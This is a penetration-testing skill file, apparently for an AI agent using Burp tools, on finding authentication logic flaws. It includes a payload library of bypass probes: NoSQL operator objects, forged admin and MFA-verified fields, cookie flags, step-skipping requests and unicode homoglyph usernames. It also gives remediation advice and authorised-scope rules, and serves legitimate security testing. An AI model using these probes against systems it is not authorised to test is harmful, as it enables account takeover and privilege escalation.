---
skill: authentication-logic-flaws
name: Authentication Logic Flaws Testing
version: 1.0.0
category: authentication
severity: critical
owasp: [A07:2021]
cwe: [CWE-287, CWE-840, CWE-799]
tags: [vapt, auth, logic, bypass]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator]
inputs: [target, login_endpoint, mfa_endpoint, reset_endpoint, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Authentication Logic Flaws

## Purpose
Detect flaws in authentication state machines — step skipping, step
reordering, type confusion, null/empty handling, case sensitivity,
unicode normalisation, TOCTOU, and business-logic bypasses.

## When to Use
- Multi-step login (password → MFA).
- Password reset flow.
- Account creation flow.
- Email verification flow.
- Registration → verification → first login flow.
- Any state machine with sequential steps.

## Preconditions & Signals
- Multi-step flows.
- State stored client-side or in cookies.
- Validation happens in one request, enforcement in another.
- Type coercion on JSON inputs (string vs number vs null vs array).
- Case-insensitive comparison without normalisation.
- TOCTOU (check then use).

## Agent Workflow

### Category 1 — Step skipping
1. Skip step 1 (password): send step 2 request directly.
2. Skip step 2 (MFA): after step 1, request protected resource.
3. Skip step 3 (email verification): request login directly.

### Category 2 — Step reordering
1. Send step 2 before step 1.
2. Send step 1, step 3, step 2.
3. Send step 1 twice with different users.

### Category 3 — Type confusion
1. Send `password` as number (JSON): `{"password": 123456}`
2. Send `password` as boolean: `{"password": true}`
3. Send `password` as null: `{"password": null}`
4. Send `password` as array: `{"password": [""]}`
5. Send `password` as object: `{"password": {"$ne": ""}}` (NoSQL injection)
6. Send `username` as array — auth bypass?
7. Duplicate fields: `{"username":"admin","username":"user"}`

### Category 4 — Empty/null handling
1. Empty password: `{"username":"admin","password":""}`
2. Missing password field: `{"username":"admin"}`
3. Null password: `{"username":"admin","password":null}`
4. Undefined vs null in JSON
5. Empty username: `{"username":"","password":"..."}`

### Category 5 — Case sensitivity
1. Username case: `Admin` vs `admin` vs `ADMIN`
2. Password case: does the app lowercase? (test against a known password
   with mixed case — should fail, not succeed)
3. Email case: `user@x.com` vs `user@X.COM`
4. Unicode case: Turkish `İ` (U+0130), `ı` (U+0131)

### Category 6 — Unicode normalisation
1. Unicode canonical equivalence: `é` (U+00E9) vs `e\u0301` (U+0065
   U+0301)
2. Zero-width characters: `user\u200b`
3. Homoglyphs: Cyrillic `а` (U+0430) vs Latin `a` (U+0061)
4. RTL override, bidi, combining characters
5. Null bytes: `user\u0000`
6. Overlong UTF-8

### Category 7 — TOCTOU (time-of-check to time-of-use)
1. Race: check account exists (valid), then flip to invalid before
   login.
2. Race: check password (valid), then race with password change.
3. Race: MFA validated, then session issued — race between.

### Category 8 — Trust boundary violations
1. Client sends `"mfa_verified": true` in body.
2. Client sends `"role": "admin"` on registration.
3. Client sends `"is_admin": true` on profile update.
4. Client sends `"auth_level": 2`.
5. Client sends `"authenticated": true` in cookie.

### Category 9 — Business logic
1. Negative balances / prices.
2. Skip payment on signup.
3. Trial extension.
4. Downgrade plan → still has premium features.
5. Free plan → pro endpoints.
6. Account merge / transfer logic.
7. Invitation acceptance logic.

### Category 10 — Parameter pollution
1. `?user=admin&user=user` — which wins?
2. `{"username":"admin","username":"user"}`
3. `?username=admin&username=` 
4. Array: `{"username":["admin","user"]}`

### Category 11 — Endpoint divergence
1. `/api/login` vs `/login`
2. `/v1/login` vs `/v2/login`
3. `/admin/login` vs `/login`
4. Web vs mobile API

### Category 12 — Error handling
1. Verbose error reveals auth logic.
2. Error message differences between steps.
3. Stack traces.

## Payload Library

**Type confusion (JSON)**
```json
{"username":"admin","password":123456}
{"username":"admin","password":true}
{"username":"admin","password":null}
{"username":"admin","password":[""]}
{"username":"admin","password":{}}
{"username":"admin","password":{"$ne":""}}
{"username":["admin","user"],"password":["x","y"]}
{"username":"admin","username":"user","password":"x"}
```

**Type confusion (form)**
```
username=admin&password=
username=admin&password=
username[]=admin&password[]=x
username=admin&username=user&password=x
```

**Empty / missing**
```
{"username":"admin"}
{"username":"admin","password":""}
{"username":"admin","password":null}
{"username":"admin","password":" "}
{"username":"","password":""}
{}
```

**Case / unicode**
```
username=Admin&password=x
username=ADMIN&password=x
username=admin&password=X
username=admin&password=x

username=user@x.com
username=user@X.COM
username=user%40x.com

username=admİn        (Turkish dotted İ)
username=admın        (Turkish dotless ı)
username=аdmin        (Cyrillic а)
username=admin\u200b  (zero-width space)
username=admin\u0000
username=user\u0301
```

**Step skipping**
```
POST /mfa/verify  {"otp":"000000"}      (without login)
GET  /dashboard                          (without login)
POST /login  {"username":"x","password":"x","step":2}
POST /mfa/verify  {"otp":"000000","user_id":"admin"}
```

**Trust boundary**
```json
{"username":"x","password":"x","role":"admin"}
{"username":"x","password":"x","is_admin":true}
{"username":"x","password":"x","mfa_verified":true}
{"username":"x","password":"x","auth_level":2}
```

**Cookie flags**
```
Cookie: mfa_verified=true
Cookie: authenticated=true
Cookie: role=admin
Cookie: auth_level=2
```

**Parameter pollution**
```
?user=admin&user=user
?user=user&user=admin
?user[]=admin&user[]=user
{"user":"admin","user":"user"}
{"user":["admin","user"]}
```

**Endpoint divergence**
```
POST /api/login  vs  POST /login
POST /api/v1/login  vs  POST /api/v2/login
POST /admin/login  vs  POST /login
```

**Race / TOCTOU**
```
Two concurrent requests: one changes password, one logs in.
```

**Error-based**
```
Send malformed JSON -> stack trace?
Send unexpected type -> verbose error?
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Auth succeeds with malformed input | Logic flaw confirmed |
| Protected resource accessed without auth | Step skipping confirmed |
| Type confusion bypasses check | Confirmed |
| Race condition bypasses auth | Confirmed |
| Parameter pollution alters auth | Confirmed |
| Endpoint divergence allows bypass | Confirmed |

## False Positives
- WAF blocks malformed input.
- Response 200 is an error page.
- Server tolerates malformed input but rejects auth (defence works).
- Race window too narrow (retry with many concurrent requests).

## Burp MCP Hooks
- `get_proxy_history` to capture the full flow.
- `send_http1_request` for each probe; maintain session state.
- `set_active_editor_contents` for constructing race requests and using
  Burp's parallel Repeater.
- `send_burp_collaborator` for OOB effects.

## Reporting
Flow, flaw category, payload, request/response evidence, protected
resource accessed, impact (account takeover, privilege escalation),
CVSS (critical).

## Remediation
- Server-side state machine with explicit transitions.
- Validate every step; reject out-of-order requests.
- Strict type checking on all inputs.
- Reject unknown fields.
- Normalise unicode (NFC).
- Case-insensitive comparison for usernames/emails with canonical form.
- Consistent behaviour across endpoints and methods.
- Reject parameter pollution (use allowlist, reject duplicates).
- Do not trust client-supplied auth flags.
- Idempotent auth checks; no TOCTOU.
- Consistent error messages.

## Safety & Rules
- Authorized scope only.
- Test only with provided test accounts.
- Do not access real user accounts.
- Stop at proof of access.
- Do not modify system state.
- Log every request.

## References
- OWASP ASVS V2
- CWE-287 / CWE-840 / CWE-799
- PortSwigger: "Authentication" and "Business logic" research
- James Kettle: "Race conditions" research